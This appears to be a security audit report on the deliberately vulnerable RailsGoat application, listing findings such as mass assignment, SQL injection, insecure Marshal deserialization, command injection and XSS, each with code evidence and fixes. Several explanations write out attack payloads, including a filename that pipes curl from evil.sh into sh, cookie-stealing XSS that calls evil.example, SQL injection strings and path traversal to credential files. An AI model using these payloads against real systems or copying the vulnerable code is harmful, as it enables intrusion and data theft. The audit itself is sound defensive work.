
## Dockerfile

### [LOW] Container runs as root user
- **File**: `Dockerfile:1-9`
- **CWE**: CWE-250 (Execution with Unnecessary Privileges)
- **Evidence**:
```
FROM --platform=linux/amd64 ruby:3.4.1
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
RUN mkdir /myapp
WORKDIR /myapp
ADD Gemfile /myapp/Gemfile
ADD Gemfile.lock /myapp/Gemfile.lock
RUN gem install bundler
RUN bundle install
ADD . /myapp
```
- **Explanation**: The Dockerfile never declares a `USER` directive, so the application runs as `root` inside the container. If an attacker achieves remote code execution through the Rails application (e.g., via RCE vulnerability or deserialization flaw), they obtain root privileges within the container, making container escapes easier and increasing blast radius on the host (e.g., writable root-mounted volumes, ability to modify the image filesystem). Add a non-root user (`RUN useradd app && chown -R app /myapp` and `USER app`) after the dependency installation steps.

### [LOW] Container image dependencies not pinned, no digest pinning of base image
- **File**: `Dockerfile:1-2`
- **CWE**: CWE-1357 (Reliance on Uncontrolled Data / Supply-Chain Weakness — CWE-1104: Use of Unmaintained Third Party Components applies to unpinned dependencies)
- **Evidence**:
```
FROM --platform=linux/amd64 ruby:3.4.1
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
```
- **Explanation**: The base image is referenced by a mutable tag rather than a digest (`ruby:3.4.1@sha256:...`), and the `apt-get install` commands do not pin package versions. Builds are therefore not reproducible: a compromised or updated upstream image/package repository can silently inject malicious code into the build (supply-chain attack, CWE-1357). Pin the base image by digest and pin apt package versions. Note that the tag `3.4.1` without a Debian suffix (e.g., `3.4.1-bookworm`) can also silently change the underlying OS between builds.

## app/controllers/admin_controller.rb

### [CRITICAL] Mass Assignment allows privilege escalation to admin
- **File**: `app/controllers/admin_controller.rb:39-45`
- **CWE**: CWE-915
- **Evidence**:
```ruby
user_params = params[:user].to_unsafe_h if params[:user].respond_to?(:to_unsafe_h)
user_params ||= params[:user]

# Filter out password fields if blank to avoid validation errors
filtered_params = user_params.reject { |k, v| (k == "password" || k == "password_confirmation") && v.blank? }

user.update(filtered_params)
```
- **Explanation**: The controller deliberately bypasses Rails strong parameters (`to_unsafe_h`) and passes attacker-controlled `params[:user]` directly to `user.update`. Any authenticated user who reaches this action can set arbitrary attributes on the target user, including `admin: true`, or set `password`/`password_confirmation` to take over any account. This is a full account-takeover and privilege-escalation primitive. The code comment itself confirms the flaw.

### [CRITICAL] Broken access control: admin authorization bypassed when `admin_id=1`
- **File**: `app/controllers/admin_controller.rb:3,75-77`
- **CWE**: CWE-862
- **Evidence**:
```ruby
before_action :administrative, if: :admin_param, except: [:get_user]
...
def admin_param
  params[:admin_id] != "1"
end
```
- **Explanation**: The `administrative` (admin-only) before_action is only executed when `params[:admin_id] != "1"`. A non-admin attacker can simply append `admin_id=1` to any request to admin actions (`dashboard`, `get_all_users`, `update_user`, `delete_user`, `analytics`) and the authorization check is skipped entirely. For example, `POST /admin/update_user?admin_id=1` with `user[admin]=true` or `user[password]=...` lets a normal user take over user ID 1 (typically an admin), and `admin_id=1` on `delete_user` destroys user 1. Authorization decisions must never depend on attacker-controlled request parameters.

### [HIGH] SQL Injection via user-controlled SELECT field list
- **File**: `app/controllers/admin_controller.rb:13,17`
- **CWE**: CWE-89
- **Evidence**:
```ruby
fields = custom_fields.join(",")
...
@analytics = Analytics.hits_by_ip(params[:ip], fields)
```
- **Explanation**: `custom_fields` returns the raw hash keys of `params[:field]` (line 71: `params.require(:field).keys`), i.e., fully attacker-controlled strings. These are joined and passed as the fields argument to `Analytics.hits_by_ip`, which interpolates them into the SELECT clause of the query (e.g., `select(fields)`). An attacker can inject arbitrary SQL through a crafted hash key, e.g. `field[* FROM users; --]=1`, leading to data exfiltration or manipulation of the database. Field lists must be whitelisted server-side.

### [MEDIUM] Sensitive user data exposed without authorization check on `get_user`
- **File**: `app/controllers/admin_controller.rb:3,27-31`
- **CWE**: CWE-862
- **Evidence**:
```ruby
before_action :administrative, if: :admin_param, except: [:get_user]
...
def get_user
  @user = User.find_by_id(params[:admin_id].to_s)
  arr = ["true", "false"]
  @admin_select = @user.admin ? arr : arr.reverse
end
```
- **Explanation**: The `get_user` action is explicitly exempted (`except: [:get_user]`) from the `administrative` authorization check, so any authenticated (non-admin) user can fetch any user's record by iterating `admin_id` values. The user object is then rendered by the view, disclosing sensitive account data (email, admin status, and any other attributes rendered), enabling user enumeration and reconnaissance for the other admin attacks.

## app/controllers/api/v1/mobile_controller.rb

### [CRITICAL] Authentication bypass via `skip_before_action :authenticated`
- **File**: `app/controllers/api/v1/mobile_controller.rb:3`
- **CWE**: CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```ruby
skip_before_action :authenticated
```
- **Explanation**: The controller explicitly skips the global `authenticated` filter for every action (`show`, `index`, and any future actions added to this controller). This means all API v1 "mobile" endpoints are accessible to unauthenticated users. Any attacker can directly query these endpoints without a session or credentials. Combined with the unsafe reflection below, this exposes the entire application's data to anonymous access.

### [HIGH] Unsafe user-controlled constantization leading to arbitrary model data exposure
- **File**: `app/controllers/api/v1/mobile_controller.rb:10` (also line 17)
- **CWE**: CWE-470 (Use of Externally-Controlled Input to Select Classes or Code, 'Unsafe Reflection') / broken access control (CWE-284)
- **Evidence**:
```ruby
if params[:class]
  model = params[:class].classify.constantize
  respond_with model.find(params[:id]).to_json
end
```
- **Explanation**: The `class` parameter is fully attacker-controlled and is used to instantiate any class in the application via `classify.constantize`. An unauthenticated attacker (due to the skipped authentication above) can enumerate arbitrary models — e.g., `GET /api/v1/mobile?class=User`, `?class=AdminUser`, `?class=ApiToken` — and dump all records via `index` (`model.all.to_json`) or fetch specific records via `show`. Since there is no whitelist of permitted classes and no authorization check, this is a complete data-exposure/broken-access-control flaw, potentially leaking password hashes, tokens, and other sensitive records.

### [LOW] Mobile-device check based on spoofable User-Agent
- **File**: `app/controllers/api/v1/mobile_controller.rb:30`
- **CWE**: CWE-290 (Authentication Bypass by Spoofing)
- **Evidence**:
```ruby
request.user_agent =~ /ios|android/i
```
- **Explanation**: The only gate in front of these unauthenticated endpoints is a User-Agent regex match, which is trivially spoofed by any attacker (e.g., `curl -A "android"`), granting access to non-browser clients that would otherwise be halted by the `before_action`. User-Agent is attacker-controlled input and must never be relied upon as a security boundary.

## app/controllers/application_controller.rb

### [HIGH] CSRF protection globally disabled
- **File**: `app/controllers/application_controller.rb:9`
- **CWE**: CWE-352
- **Evidence**:
```
  # Prevent CSRF attacks by raising an exception.
  # For APIs, you may want to use :null_session instead.
  #protect_from_forgery with: :exception
```
- **Explanation**: The `protect_from_forgery` call is commented out, so no CSRF token verification is performed anywhere in the application (all controllers inherit from `ApplicationController` and there is no per-controller re-enablement shown). Any attacker-controlled website can submit cross-site POST/PUT/DELETE requests (e.g., fund transfers, profile changes, privilege changes) using the victim's ambient cookie/session credentials (`cookies[:auth_token]` / `session[:user_id]` are used for authentication, so they are sent automatically). Combined with the fact that the `authenticated` filter runs on every request and the app is clearly session-cookie based, this makes every state-changing endpoint exploitable via CSRF.

### [HIGH] Sanitization helper is a no-op, allowing XSS/CSS injection
- **File**: `app/controllers/application_controller.rb:58-60`
- **CWE**: CWE-79
- **Evidence**:
```
  def sanitize_font(css)
    css
  end
```
- **Explanation**: `sanitize_font` is exposed as a view helper (`helper_method :sanitize_font`) but returns its input completely unmodified. Any view or controller code that relies on it to sanitize user-supplied CSS/font markup (e.g., profile fields, styled user content) will render that content raw. An attacker can inject `style` attributes or CSS containing `expression()`/`url(javascript:...)` payloads or HTML breakout payloads, achieving stored or reflected cross-site scripting (script execution in other users' browsers, session hijacking via the auth token cookie).

### [MEDIUM] Host header injection into mailer URL options
- **File**: `app/controllers/application_controller.rb:14-15`
- **CWE**: CWE-640
- **Evidence**:
```
    ActionMailer::Base.default_url_options[:protocol] = request.protocol
    ActionMailer::Base.default_url_options[:host]     = request.host_with_port
```
- **Explanation**: The mailer's base URL is set directly from the attacker-controllable `Host` header of the incoming HTTP request (`request.host_with_port`). Since `default_url_options` is a global, class-level setting on `ActionMailer::Base`, an attacker who sends a request with a crafted `Host: evil.com` header poisons the host used to generate links in all subsequent emails (application-wide race window). Emails such as password resets or account confirmations will then contain links pointing to the attacker's domain, enabling password-reset token theft and phishing.

_No other vulnerabilities found._

## app/controllers/benefit_forms_controller.rb

### [HIGH] Arbitrary file read via path traversal in `download`
- **File**: `app/controllers/benefit_forms_controller.rb:11-13`
- **CWE**: CWE-22
- **Evidence**:
```ruby
path = params[:name]
file = params[:type].constantize.new(path)
send_file file, disposition: "attachment"
```
- **Explanation**: The `name` parameter is taken directly from user input and passed to `send_file` without any sanitization, whitelist check, or confinement to the uploads directory. An attacker authenticated as any user can request e.g. `?name=/etc/passwd&type=File` or `?name=config/master.key&type=File` and read arbitrary files on the server, including Rails credentials, database configuration (`config/database.yml`), and application secrets. Additionally, there is no authorization check tying the requested file to `current_user`, so even non-traversing names allow any user to download any other user's uploaded benefit documents.

### [HIGH] Unsafe constantization of user-controlled parameter
- **File**: `app/controllers/benefit_forms_controller.rb:12`
- **CWE**: CWE-470
- **Evidence**:
```ruby
file = params[:type].constantize.new(path)
```
- **Explanation**: `params[:type]` is converted into a class via `constantize` and instantiated with an attacker-controlled constructor argument. An attacker can instantiate arbitrary classes in the application's namespace (e.g., `Kernel`, `IO`, `File`, `Object`, or any service object). Depending on available classes, this can be leveraged for information disclosure (e.g., `File.new` feeding `send_file`, as above), triggering arbitrary constructor side effects, or as a gadget toward remote code execution in combination with other classes. User input should never be used for dynamic class lookup; a whitelist (e.g., `{"pdf" => "File", ...}`) should be used instead.

## app/controllers/password_resets_controller.rb

### [CRITICAL] Insecure Deserialization via Marshal.load on user-controlled input
- **File**: `app/controllers/password_resets_controller.rb:6`
- **CWE**: CWE-502
- **Evidence**:
```ruby
user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?
```
- **Explanation**: The `reset_password` action deserializes an attacker-supplied, Base64-encoded parameter directly with `Marshal.load`. Ruby's `Marshal` deserialization of untrusted data enables arbitrary object instantiation and can be trivially exploited to achieve remote code execution (e.g., via gadget chains available in Rails/ActiveSupport such as `ERB`/`Kernel#system` payloads). An attacker simply POSTs a crafted serialized object to `/password_resets/reset_password`, bypassing authentication entirely (the controller explicitly skips the `authenticated` filter). This is full unauthenticated RCE.

### [HIGH] Predictable, non-expiring password reset token (MD5 of email + user ID)
- **File**: `app/controllers/password_resets_controller.rb:47-49`
- **CWE**: CWE-640
- **Evidence**:
```ruby
def generate_token(id, email)
  hash = Digest::MD5.hexdigest(email)
  "#{id}-#{hash}"
end
```
- **Explanation**: The password reset token is entirely deterministic: `"<user_id>-MD5(email)"`. No secret key, randomness, or expiry is involved. An attacker who knows (or guesses) a victim's user ID and email address — information commonly leaked by user enumeration, public profiles, or data breaches — can compute the reset token offline without ever receiving the email, then call `confirm_token` and `reset_password` to take over the account. Additionally, tokens never expire and are reusable, so any previously generated token remains valid indefinitely. Note also that `reset_password` itself never validates a token at all (see line 8-10), so the token check can be bypassed entirely.

### [MEDIUM] Reflected XSS via html_safe on unsanitized request parameter
- **File**: `app/controllers/password_resets_controller.rb:36`
- **CWE**: CWE-79
- **Evidence**:
```ruby
flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
```
- **Explanation**: The attacker-controlled `email` parameter is interpolated into the flash message and explicitly marked `html_safe`, which bypasses Rails' output encoding. When the flash is rendered on the login page, injected script executes. An attacker crafts a link such as `/password_resets/send_forgot_password?email=<script>fetch('//evil/'+document.cookie)</script>` and sends it to a victim; the resulting error page renders the payload in the trusted application origin, enabling session hijacking or phishing under the app's domain.

## app/controllers/pay_controller.rb

### [HIGH] Insecure Direct Object Reference in `destroy` – any user can delete any pay record
- **File**: `app/controllers/pay_controller.rb:28-36`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```ruby
def destroy
  pay = Pay.find_by_id(params[:id])
  if pay.present? and pay.destroy
    ...
```
- **Explanation**: The record is looked up solely by the attacker-supplied `params[:id]` with no check that it belongs to `current_user` (unlike `show`, which uses `current_user.pay`). Any authenticated user can enumerate/delete other users' direct-deposit records by iterating over `id` values. Exploitation is trivial: `DELETE /pay/123` deletes another user's pay record. The fix is to scope the lookup, e.g. `current_user.pay.find_by_id(params[:id])`, or verify `pay.user_id == current_user.id` before destroying.

### [HIGH] Arbitrary decryption oracle endpoint for sensitive data
- **File**: `app/controllers/pay_controller.rb:38-43`
- **CWE**: CWE-640 / CWE-327 related (Broken Access Control over cryptographic operation; Decryption Oracle)
- **Evidence**:
```ruby
def decrypted_bank_acct_num
  decrypted = Encryption.decrypt_sensitive_value(params[:value_to_decrypt])
  respond_to do |format|
    format.json { render json: {account_num: decrypted || "No Data" } }
  end
end
```
- **Explanation**: This action decrypts any attacker-supplied ciphertext and returns the plaintext with no authorization check tying the value to `current_user`. Any authenticated user who can obtain ciphertexts of other users' bank account numbers (e.g., from database access, backups, logs, or another IDOR that exposes stored values) can have the application decrypt them for free, defeating the purpose of encrypting "sensitive values." It also functions as a general decryption oracle against the application's key. Access should be restricted (e.g., admin-only, or only allow decrypting values belonging to `current_user` after re-encrypting/verifying), and ideally decryption of bank account numbers should not be exposed as a raw value-returning endpoint at all.

## app/controllers/sessions_controller.rb

### [HIGH] Open Redirect via attacker-controlled `url` parameter
- **File**: `app/controllers/sessions_controller.rb:12` (used at line 26)
- **CWE**: CWE-601
- **Evidence**:
```ruby
path = params[:url].present? ? params[:url] : home_dashboard_index_path
...
redirect_to path
```
- **Explanation**: The `url` parameter is taken directly from the request and passed to `redirect_to` without any validation against a whitelist of trusted hosts or restriction to relative paths. An attacker can craft a login link such as `https://victim.example/sessions/new?url=https://evil.example.com/phish`. After the victim authenticates, `redirect_to "https://evil.example.com/phish"` sends them to an attacker-controlled site. Because the redirect only happens after successful login, it is especially effective for phishing: the victim sees a legitimate login page, enters valid credentials, and is then dropped on the attacker's site (e.g., a fake "session expired" page), lending credibility to the phishing attempt. It can also be abused to pass a user through an attacker URL for tracking or to trigger browser-based attacks via `javascript:` scheme URLs if the framework does not block them.

## app/controllers/tutorials_controller.rb

### [HIGH] Reversible ReDoS via nested quantifiers in username validation (unauthenticated)
- **File**: `app/controllers/tutorials_controller.rb:57`
- **CWE**: CWE-1333
- **Evidence**:
```
username_pattern = /^(a+)+$/
...
is_valid = username =~ username_pattern
```
- **Explanation**: The pattern `^(a+)+$` is the canonical catastrophic-backtracking regex: the inner `+` inside an outer `+` gives exponential backtracking on non-matching input (e.g. a long string of `a`s terminated by a single `b`). Because line 4 (`skip_before_action :authenticated`) removes authentication from every action in this controller, any anonymous attacker can repeatedly POST oversized `username` values to `redos_username`, pegging the Ruby VM's regex engine. Even with Rails 8's default `Regexp.timeout = 1`, each request burns a full second of CPU per worker, so concurrent requests easily exhaust the thread pool / worker processes — a trivial unauthenticated denial-of-service. The rescue block only converts the hang into a 400 response; it does not mitigate the resource exhaustion.

### [MEDIUM] ReDoS-prone custom email regex, unauthenticated resource consumption
- **File**: `app/controllers/tutorials_controller.rb:23`
- **CWE**: CWE-1333
- **Evidence**:
```
email_pattern = /^([a-zA-Z0-9_\-\.]+)@((\[[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}\.)|(([a-zA-Z0-9\-]+\.)+))([a-zA-Z]{2,4}|[0-9]{1,3})(\]?)$/
...
is_valid = email =~ email_pattern
```
- **Explanation**: The domain portion `(([a-zA-Z0-9\-]+\.)+)` is a nested-quantifier construct (`(X+\.)+`) that requires quadratic-or-worse backtracking on crafted non-matching input (long alphanumeric sequences that never terminate in a valid TLD), and the character-class ambiguity between `.`/`-`/`_` across groups amplifies the work. As with `redos_username`, `skip_before_action :authenticated` (line 4) makes this endpoint reachable without any credentials, so an attacker can send many large `email` parameters to consume regex-engine CPU per request. The `Regexp::TimeoutError` rescue caps any single match at ~1s but does not prevent aggregate CPU exhaustion under concurrent requests. The safe alternative already exists in this file at line 89 (`URI::MailTo::EMAIL_REGEXP`).

### [MEDIUM] Authentication explicitly disabled for the entire controller
- **File**: `app/controllers/tutorials_controller.rb:4`
- **CWE**: CWE-306
- **Evidence**:
```
skip_before_action :authenticated
```
- **Explanation**: This controller-wide `skip_before_action :authenticated` makes every endpoint in `TutorialsController` (`credentials`, `redos_email`, `redos_username`, `supply_chain`, `check_dependencies`) reachable by unauthenticated users. Since these endpoints perform CPU-intensive regex evaluation and expose internal security-posture details (dependency state, CDN/SRI weaknesses in `app/views/layouts/application.html.erb`, locations of weak controls), this constitutes missing authentication on attack surface that aids reconnaissance and enables the unauthenticated denial-of-service described above. If these routes must stay public for training purposes they should at minimum be gated (authentication, rate limiting, or environment restriction); no such control is present in the shown code.

## app/controllers/users_controller.rb

### [CRITICAL] SQL Injection in user lookup
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-89
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]
```
- **Explanation**: The user-supplied `params[:user][:id]` is interpolated directly into a SQL WHERE clause. An attacker can submit an `id` such as `' OR '1'='1` (or use `') UNION SELECT ...--`) to bypass the lookup, retrieve arbitrary user records, or extract/modify database data depending on the query context. Since this endpoint is reachable by any authenticated user, the database is fully exposed to injection. Parameterized queries (`User.find_by(id: params[:user][:id])`) must be used instead.

### [HIGH] Mass assignment of arbitrary attributes on registration (admin escalation)
- **File**: `app/controllers/users_controller.rb:50`
- **CWE**: CWE-915
- **Evidence**:
```ruby
def user_params
  params.require(:user).permit!
end
```
- **Explanation**: `permit!` whitelists every parameter, so during account creation an attacker can POST additional attributes such as `user[admin]=true` (and any other sensitive column, e.g. password reset tokens if present). Since the controller then logs the user in (`session[:user_id] = user.id`), an attacker can self-register an administrator account and gain full administrative access. Only explicitly permitted attributes should be allowed.

### [HIGH] Broken access control (IDOR) in account update
- **File**: `app/controllers/users_controller.rb:29-34`
- **CWE**: CWE-639
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]

if user
  user.update(user_params_without_password)
  if params[:user][:password].present? && (params[:user][:password] == params[:user][:password_confirmation])
    user.password = params[:user][:password]
  end
```
- **Explanation**: The `update` action never verifies that the target user (`params[:user][:id]`) belongs to `current_user`. Any authenticated user can update another user's email, first/last name, and set a new password on the victim's account by supplying the victim's user ID — enabling account takeover of arbitrary users. The lookup must be scoped to `current_user` (e.g., `current_user` only, or `User.where(id: current_user.id)`), and password changes should require the current password.

### [HIGH] Privilege escalation via mass assignment in update
- **File**: `app/controllers/users_controller.rb:55`
- **CWE**: CWE-269
- **Evidence**:
```ruby
def user_params_without_password
  params.require(:user).permit(:email, :admin, :first_name, :last_name)
end
```
- **Explanation**: The `:admin` attribute is explicitly permitted in the update path. Any authenticated user can send `user[admin]=true` to elevate their own account (or any account, given the IDOR above) to administrator, gaining full control of the application. `:admin` must be removed from the permitted list and role changes handled only in dedicated admin-only actions.

## app/controllers/work_info_controller.rb

### [HIGH] Insecure Direct Object Reference / Broken Access Control (IDOR)
- **File**: `app/controllers/work_info_controller.rb:4`
- **CWE**: CWE-639
- **Evidence**:
```ruby
@user = User.find_by(id: params[:user_id])
if !(@user) || @user.admin
  flash[:error] = "Sorry, no user with that user id exists"
  redirect_to home_dashboard_index_path
end
```
- **Explanation**: The controller loads the record identified by the attacker-controlled `params[:user_id]` without verifying that it belongs to the currently authenticated user (no `current_user` check or authorization framework such as Pundit/CanCanCan). Any authenticated user can enumerate or guess other users' IDs and view their work information by simply requesting `?user_id=<victim_id>`. The only restriction is that the target cannot be an admin, which does nothing to protect regular users' data. This is a classic IDOR allowing horizontal privilege escalation and unauthorized disclosure of sensitive employment/personnel data. The fix is to enforce server-side authorization, e.g. restrict the lookup to `current_user` or verify `@user.id == current_user.id` (or an explicit permission check) before rendering.

## app/models/benefits.rb

### [CRITICAL] OS command injection via unsanitized filename in shell command
- **File**: `app/models/benefits.rb:15`
- **CWE**: CWE-78
- **Evidence**:
```ruby
silence_streams(STDERR) { system("cp #{full_file_name} #{data_path}/bak#{Time.zone.now.to_i}_#{file.original_filename}") }
```
- **Explanation**: `file.original_filename` is attacker-controlled input from an uploaded file (e.g., a multipart form field). The filename is interpolated directly into a string passed to `system()`, so a filename such as `x; curl http://evil.sh/p.sh | sh; #` (or using backticks/`$(...)`) results in arbitrary command execution on the server with the privileges of the Rails process. Combined with the path traversal below, the attacker fully controls both operands of the `cp` command. The fix is to never build shell strings from user input — use `FileUtils.cp` with separated arguments instead of `system`.

### [CRITICAL] Arbitrary file write via path traversal in upload filename
- **File**: `app/models/benefits.rb:6-8`
- **CWE**: CWE-22 (and CWE-434 unrestricted file upload)
- **Evidence**:
```ruby
full_file_name = "#{data_path}/#{file.original_filename}"
f = File.open(full_file_name, "wb+")
f.write file.read
```
- **Explanation**: `file.original_filename` is taken verbatim from the upload request and concatenated into a filesystem path without any sanitization or `File.basename` call. An attacker can supply a crafted filename such as `../../config/initializers/evil.rb` or `../../../public/shell.php` to write arbitrary content to any location writable by the application user. Because the content is also attacker-controlled (`file.read`), this can lead directly to remote code execution (e.g., overwriting a Rails initializer, crontab, or an SSH authorized_keys file) or defacement. Additionally, since the target directory is `public/data`, even non-traversal uploads are stored in a web-served directory where uploaded content (e.g., an `.html` file for stored XSS) is served by the web server without access control. The filename should be normalized with `File.basename`, validated against an allowlist, and the file should be written with a server-generated random name outside the public root.

## app/models/user.rb

### [HIGH] Passwords hashed with unsalted MD5
- **File**: `app/models/user.rb:55` (also `:45`)
- **CWE**: CWE-916
- **Evidence**:
```ruby
def hash_password
  if will_save_change_to_password?
    self.password = Digest::MD5.hexdigest(self.password)
  end
end
```
and in `authenticate`:
```ruby
if user.password == Digest::MD5.hexdigest(password)
```
- **Explanation**: Passwords are stored as unsalted MD5 digests. MD5 is a fast, broken hash; attackers can crack the entire user table offline with commodity GPUs (billions of guesses/sec) or precomputed rainbow tables. The absence of a salt means identical passwords produce identical hashes, enabling attacks across all users at once and revealing which users share passwords. Any database leak (SQLi, backup exposure, log dump) results in near-total credential compromise, especially given the weak minimum length of 6 enforced by the validation. Passwords must be hashed with a slow, salted KDF such as bcrypt, Argon2, or PBKDF2 (e.g., `has_secure_password` / `BCrypt::Password.create`).

### [MEDIUM] Account enumeration via distinct authentication errors
- **File**: `app/models/user.rb:44-48`
- **CWE**: CWE-204
- **Evidence**:
```ruby
user = find_by_email(email)
raise "#{email} doesn't exist!" if !(user)
if user.password == Digest::MD5.hexdigest(password)
  auth = user
else
  raise "Incorrect Password!"
end
```
- **Explanation**: The authentication routine returns clearly distinguishable errors: `"#{email} doesn't exist!"` for unknown emails versus `"Incorrect Password!"` for existing accounts. An attacker can iterate over a list of email addresses (e.g., harvested from a breach) against the login endpoint and reliably determine which addresses are registered, then focus password-guessing or phishing attacks only on valid accounts. The message also echoes attacker-controlled input back, inviting further misuse. Authentication should return a single generic "Invalid email or password" error regardless of whether the account exists, and ideally perform a dummy hash computation to equalize response timing.

## app/models/work_info.rb

### [HIGH] Sensitive data (SSN) stored in plaintext due to disabled encryption callback
- **File**: `app/models/work_info.rb:5`
- **CWE**: CWE-312
- **Evidence**:
```ruby
#before_save :encrypt_ssn
```
- **Explanation**: The `before_save :encrypt_ssn` hook that encrypts the SSN before persisting it is commented out. As a result, `self.SSN` is written to the database in cleartext while the encryption/decryption code (`encrypt_ssn`/`decrypt_ssn`/`last_four`) still assumes it is encrypted. Any attacker with database access — via SQL injection, a leaked DB backup, or a compromised read-only DB user — obtains every employee's full Social Security Number directly. The developer comment `# We should probably use this` confirms the protection is knowingly disabled. Re-enabling the callback (and migrating any already-plaintext rows) is required.

### [HIGH] Hardcoded, globally shared encryption key for PII encryption
- **File**: `app/models/work_info.rb:29-32`
- **CWE**: CWE-321
- **Evidence**:
```ruby
def key
  raise "Key Missing" unless KEY.present?
  KEY
end
```
- **Explanation**: The AES key used to encrypt all SSNs is a single global constant (`KEY`), loaded from application configuration/code rather than being derived per user or stored in a proper secrets/KMS system. A single hardcoded key shared by every record means that one key compromise (e.g., a leaked source repository, CI artifact, or container image) decrypts the entire `encrypted_ssn` column for all users. Additionally, `aes.key = key[0..31]` silently truncates whatever key material exists to 32 bytes, masking key-rotation or key-generation errors. The key should be stored in a secrets manager/KMS and rotated per record or per user where feasible.

### [MEDIUM] Unauthenticated AES-CBC encryption (malleable ciphertext / padding oracle exposure)
- **File**: `app/models/work_info.rb:21-27`
- **CWE**: CWE-327
- **Evidence**:
```ruby
aes = OpenSSL::Cipher.new(cipher_type)
aes.decrypt
aes.key = key[0..31]
aes.iv = iv if iv != nil
aes.update(self.encrypted_ssn) + aes.final
```
- **Explanation**: SSNs are encrypted with `aes-256-cbc` without any MAC/HMAC over the ciphertext (no encrypt-then-MAC). CBC ciphertext is malleable: an attacker who can write to the `encrypted_ssn`/`iv` columns (e.g., through SQL injection or a compromised app tier) can flip bits in ciphertext blocks to predictably alter decrypted plaintext digits, or perform padding-oracle attacks if decryption errors/failures are distinguishable in responses or logs. Use an AEAD mode such as AES-GCM, or encrypt-then-MAC, instead of raw CBC.

## app/views/layouts/shared/_header.html.erb

### [HIGH] Stored XSS via `html_safe` on user-controlled data
- **File**: `app/views/layouts/shared/_header.html.erb:47`
- **CWE**: CWE-79
- **Evidence**:
```erb
<span class="text-dark"><%= current_user.first_name.html_safe %></span>
```
- **Explanation**: `current_user.first_name` is user-supplied data (set at registration or via account settings). Calling `.html_safe` on it marks the string as trusted, bypassing Rails' output escaping. An attacker can register an account with a first name such as `<script>fetch('https://evil.example/?c='+document.cookie)</script>` (or `<img src=x onerror=...>`), and the payload will be rendered raw in the header on every page the victim loads. Since this header is rendered for the authenticated user, the impact is session hijacking/cookie theft and arbitrary script execution in the victim's browser; if admin users view content containing other users' names anywhere this sink is reused, it also enables stored XSS against other accounts. The injected comment block (lines 41–46) explicitly documents the intentional misuse of `html_safe`.

## app/views/sessions/new.html.erb

### [HIGH] Reflected DOM XSS via `location.hash` written with `document.write`
- **File**: `app/views/sessions/new.html.erb`:89
- **CWE**: CWE-79 (Cross-site Scripting, Improper Neutralization of Input During Web Page Generation)
- **Evidence**:
```
var hashParam = location.hash.split("#")[1];
if (hashParam) {
  var paramName = hashParam.split('=')[0];
  var paramValue = decodeURIComponent(hashParam.split('=')[1]);
  // VULNERABLE: Directly writing user input to DOM
  document.write("<div class='alert alert-info mt-3'>" + paramValue + "</div>");
}
```
- **Explanation**: The value of the URL fragment (`location.hash`) is fully attacker-controlled, decoded, and concatenated directly into HTML that is injected into the document via `document.write`. A victim who clicks a crafted link such as `https://<host>/login#lang=<img src=x onerror="fetch('https://evil.example/?c='+document.cookie)">` gets arbitrary JavaScript executed in the context of the application. Since this is the login page, an attacker can inject a fake login form or keylogger to phish credentials, or exfiltrate any existing session cookies (if not `HttpOnly`) and hijack sessions. The vulnerability is trivially exploitable by unauthenticated attackers via phishing, since hash fragments are not sent to the server and therefore bypass any server-side filtering.

## config/initializers/constants.rb

### [HIGH] Hardcoded cryptographic salt and IV in source code
- **File**: `config/initializers/constants.rb`:2-4
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-329 (Generation of Predictable IV with CBC mode)
- **Evidence**:
```ruby
ACCESS_TOKEN_SALT = "S4828341189aefiasd#ASDF"

RG_IV = "PPKLKAJDKGHALDJL482823458028"
```
- **Explanation**: The application hardcodes cryptographic material directly in source control. `ACCESS_TOKEN_SALT` is the static salt used to derive or hash access tokens; `RG_IV` is a static initialization vector reused for every encryption operation. Any attacker with access to the repository, a leaked source build, or a public repo can recover these values. With the salt known, token values become brute-forceable/offline-verifiable (defeating the purpose of salting), and with a fixed IV, encryption under the same key becomes deterministic — identical plaintexts yield identical ciphertexts, enabling pattern analysis and known-plaintext attacks (e.g., against AES-CBC). Exploitation: an attacker extracts these constants, then forges or verifies access tokens offline or decrypts captured ciphertexts. Impact: authentication bypass and confidentiality loss of encrypted data. Fix: generate salts per-record with a CSPRNG (`SecureRandom`), generate a fresh random IV per encryption operation and prepend it to the ciphertext, and load any true secrets from a secret manager or environment variables, not the codebase.

## config/initializers/key.rb

### [MEDIUM] Hardcoded cryptographic key in source code
- **File**: `config/initializers/key.rb:16`
- **CWE**: CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```
if Rails.env.production?
  # Specify env variable/location/etc. to retrieve key from
else
  KEY = "123456789101112123456789101112123456789101112"
end
```
- **Explanation**: A static, hard-coded cryptographic key is embedded directly in the source code and committed to the repository. Any attacker with access to the codebase (e.g., via a leaked repository, exposed CI artifacts, or a compromised developer account) can retrieve the key and use it to decrypt ciphertexts it protects, forge MACs/tokens, or impersonate the application's cryptographic operations. Additionally, because the key is identical across all non-production deployments, compromise of one environment compromises all others using the same key. The correct approach is to inject the key at runtime from a secrets manager or environment variable, as noted in the comments but not actually implemented.

## config/initializers/session_store.rb

### [MEDIUM] Session Cookie Missing HttpOnly Flag Enables JavaScript Access
- **File**: `config/initializers/session_store.rb:4`
- **CWE**: CWE-1004
- **Evidence**:
```
Railsgoat::Application.config.session_store :cookie_store, key: "_railsgoat_session", httponly: false
```
- **Explanation**: The session cookie is explicitly configured with `httponly: false`, which instructs the browser to expose the session cookie to client-side JavaScript via `document.cookie`. Any XSS vulnerability elsewhere in the application allows an attacker to read the `_railsgoat_session` cookie and exfiltrate it, enabling full session hijacking (account takeover) even if the XSS itself is short-lived. The session cookie also does not set the `secure` flag, so it could additionally be captured if transmitted over plaintext HTTP. Exploitation: attacker injects a script payload (e.g., via a stored comment field or reflected parameter) that executes `fetch('https://evil.example/?c='+document.cookie)`; the victim's session cookie is sent to the attacker, who replays it to impersonate the user. Impact: session hijacking and account compromise. Fix: remove `httponly: false` (the default for `:cookie_store` is HttpOnly) and add `secure: true`.

